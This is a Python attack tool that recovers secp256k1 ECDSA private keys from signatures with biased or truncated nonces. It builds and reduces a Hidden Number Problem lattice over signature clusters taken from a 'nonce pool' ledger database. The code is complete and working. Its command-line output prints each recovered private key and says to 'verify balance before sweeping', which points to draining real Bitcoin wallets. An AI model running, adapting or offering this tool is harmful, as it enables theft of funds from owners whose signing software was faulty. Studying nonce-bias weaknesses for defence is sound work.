#!/usr/bin/env python3
"""hnp -- lattice solver for biased ECDSA nonces (Hidden Number Problem).

Pool-6 lane of the nonce pool: exact-r reuse and +/-c offsets only catch
*identical-ish* nonces. This catches the much more common case where a
faulty signer produces nonces with biased bits -- e.g. truncated nonces
(k < 2^b), short RNG outputs, or nonces with known zero top bits. Given
enough signatures from one pubkey, lattice reduction (LLL via
python-flint / fplll) recovers the private key directly:

    s_i * k_i = z_i + r_i * d   (mod n)
    =>  k_i = a_i * d + b_i - l_i * n,   a_i = r_i/s_i, b_i = z_i/s_i
    with 0 <= k_i < X = 2^b  (the unknown/bound part).

The (m+2)-dim lattice from jvdsn/crypto-attacks attacks/hnp is built
scaled by n so every entry stays an integer, reduced with fplll, and
every plausible short vector is verified against the pubkey -- wrong
bounds or unlucky lattices simply produce no candidate.

Needs >= ~256/(256-b) signatures for bound 2^b; in practice:
  b=128 -> ~4 sigs, b=192 -> ~6, b=224 -> ~16, b=240 -> ~24, b=248 -> ~40+

CLI (offline analysis of the pool ledger):
    python -m kpool.hnp --db ledger.db --top 20
    python -m kpool.hnp --pubkey <hex> --db ledger.db
"""

import argparse
import sqlite3
import time

from coincurve import PrivateKey

N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141

try:
    import flint
    _HAVE_FLINT = True
except Exception:
    flint = None
    _HAVE_FLINT = False


def _pubkey_hex(d: int, compressed: bool = True) -> str:
    return PrivateKey((d % N).to_bytes(32, "big")).public_key \
        .format(compressed=compressed).hex()


def verify_d(d: int, pubkey: str) -> bool:
    """Public alias: candidate privkey -> does it produce this pubkey?"""
    return _verify_d(d, pubkey)


def _verify_d(d: int, pubkey: str) -> bool:
    """Candidate privkey -> does it produce this pubkey?"""
    if not (1 <= d < N):
        return False
    try:
        pk = PrivateKey(d.to_bytes(32, "big")).public_key
        return (pk.format(compressed=True).hex() == pubkey or
                pk.format(compressed=False).hex() == pubkey)
    except Exception:
        return False


def _norm_sigs(sigs, max_sigs=48):
    """-> list of (a_i, b_i) with a_i = r/s, b_i = z/s (mod n),
    deduped by r, z required. ECDSA records only."""
    seen = set()
    out = []
    for rec in sigs:
        try:
            if isinstance(rec, dict):
                r = int(rec["r"], 16); s = int(rec["s"], 16)
                z = int(rec["z"], 16) if rec.get("z") else None
            else:
                r, s, z = rec
                r = int(r, 16) if isinstance(r, str) else r
                s = int(s, 16) if isinstance(s, str) else s
                z = (int(z, 16) if isinstance(z, str) else z) \
                    if z is not None else None
        except (KeyError, TypeError, ValueError):
            continue
        if z is None or s % N == 0 or r in seen:
            continue
        seen.add(r)
        try:
            si = pow(s, -1, N)
        except ValueError:
            continue
        out.append(((r * si) % N, (z * si) % N, r, s, z))
        if len(out) >= max_sigs:
            break
    return out


def _try_bound(ab, X: int, m: int, pubkey: str):
    """One lattice attempt for nonce bound X=2^b. Returns d or None."""
    rows = []
    for i in range(m):
        row = [0] * (m + 2)
        row[i] = N * N
        rows.append(row)
    rowm = [0] * (m + 2)
    rowm1 = [0] * (m + 2)
    for i, (a, b, *_rest) in enumerate(ab):
        rowm[i] = a * N
        rowm1[i] = (b - X // 2) * N
    rowm[m] = X
    rowm1[m + 1] = X * N
    rows += [rowm, rowm1]

    A = flint.fmpz_mat(m + 2, m + 2)
    for i, row in enumerate(rows):
        for j, v in enumerate(row):
            A[i, j] = v
    R = A.lll()

    cands = set()
    for row in range(R.nrows()):
        for sgn in (1, -1):
            v = [sgn * int(R[row, j]) for j in range(m + 2)]
            if abs(v[m + 1]) != X * N:
                continue
            # coord m holds d*X in the scaled lattice
            if v[m] % X == 0:
                cands.add((v[m] // X) % N)
            # fallback: recover k_i then d = (s_i k_i - z_i)/r_i
            for i, (a, b, r, s, z) in enumerate(ab):
                kv = v[i] // N + X // 2
                if 0 <= kv < X:
                    try:
                        cands.add(((s * kv - z) * pow(r, -1, N)) % N)
                    except ValueError:
                        pass
    for d in cands:
        if _verify_d(d, pubkey):
            return d
    return None


def solve_cluster(pubkey: str, sigs, bounds=None, max_sigs=48,
                  deadline=None):
    """Try to recover the privkey for `pubkey` from biased-nonce sigs.

    sigs: iterable of dicts {r,s,z} (hex) or (r,s,z) tuples.
    bounds: iterable of nonce bit-bounds b (k < 2^b); default sweeps
        feasible bounds high->low. Returns (d_int, bound_b) or
        (None, None)."""
    if not _HAVE_FLINT:
        return None, None
    if len(pubkey) not in (66, 130):
        return None, None          # x-only schnorr: different problem
    ab = _norm_sigs(sigs, max_sigs)
    m = len(ab)
    if m < 4:
        return None, None
    if bounds is None:
        # largest useful bound: need m*(256-b) > 256 + slack
        b_hi = min(254, 256 - (264 // m) - 1)
        bounds = range(b_hi, 31, -4)
    for b in bounds:
        if deadline and time.time() > deadline:
            break
        # feasibility prune: need enough known bits across sigs
        if m * (256 - b) <= 256 + 8:
            continue
        d = _try_bound(ab[:m], 1 << b, m, pubkey)
        if d is not None:
            return d, b
    return None, None


# ------------------------------------------------------------- ledger io ---

def clusters_from_db(db_path, min_sigs=5, ecdsa_only=True):
    """-> [(pubkey, [(r,s,z), ...]), ...] biggest clusters first."""
    con = sqlite3.connect(db_path)
    try:
        rows = con.execute(
            "SELECT pubkey, COUNT(*) c FROM nonce_sigs"
            " WHERE z IS NOT NULL AND z != '' GROUP BY pubkey"
            " HAVING c >= ? ORDER BY c DESC", (min_sigs,)).fetchall()
        out = []
        for pub, _c in rows:
            if ecdsa_only and len(pub) == 64:
                continue                      # schnorr x-only
            sigs = con.execute(
                "SELECT r,s,z FROM nonce_sigs WHERE pubkey=?"
                " AND z IS NOT NULL AND z != '' ORDER BY id DESC LIMIT 48",
                (pub,)).fetchall()
            out.append((pub, sigs))
        return out
    finally:
        con.close()


def main():
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--db", default="ledger.db")
    ap.add_argument("--pubkey", default=None,
                    help="analyze a single pubkey cluster")
    ap.add_argument("--min-sigs", type=int, default=5)
    ap.add_argument("--top", type=int, default=10,
                    help="only the N largest clusters")
    ap.add_argument("--max-sigs", type=int, default=48)
    ap.add_argument("--bound", type=int, default=None,
                    help="single nonce bound b (k < 2^b) instead of sweep")
    ap.add_argument("--deadline", type=float, default=600.0,
                    help="seconds budget per cluster")
    args = ap.parse_args()

    if args.pubkey:
        con = sqlite3.connect(args.db)
        sigs = con.execute(
            "SELECT r,s,z FROM nonce_sigs WHERE pubkey=?"
            " AND z IS NOT NULL AND z != '' ORDER BY id DESC",
            (args.pubkey,)).fetchall()
        con.close()
        clusters = [(args.pubkey, sigs)]
    else:
        clusters = clusters_from_db(args.db, args.min_sigs)[:args.top]

    print(f"[hnp] {len(clusters)} cluster(s), flint="
          f"{'yes' if _HAVE_FLINT else 'NO -- pip install python-flint'}")
    for pub, sigs in clusters:
        t0 = time.time()
        bounds = [args.bound] if args.bound else None
        d, b = solve_cluster(pub, sigs, bounds=bounds,
                             max_sigs=args.max_sigs,
                             deadline=t0 + args.deadline)
        dt = time.time() - t0
        if d is not None:
            comp = _pubkey_hex(d, True)
            uncomp = _pubkey_hex(d, False)
            print(f"[hnp] RECOVERED pub={pub[:20]}... bound=2^{b} "
                  f"privkey={d:064x} ({dt:.1f}s)")
            print(f"     p2pkh/p2wpkh derivable; verify balance before "
                  f"sweeping. comp={comp[:20]}... unc={uncomp[:20]}...")
        else:
            print(f"[hnp] no luck pub={pub[:20]}... "
                  f"({len(sigs)} sigs, {dt:.1f}s)")


if __name__ == "__main__":
    main()
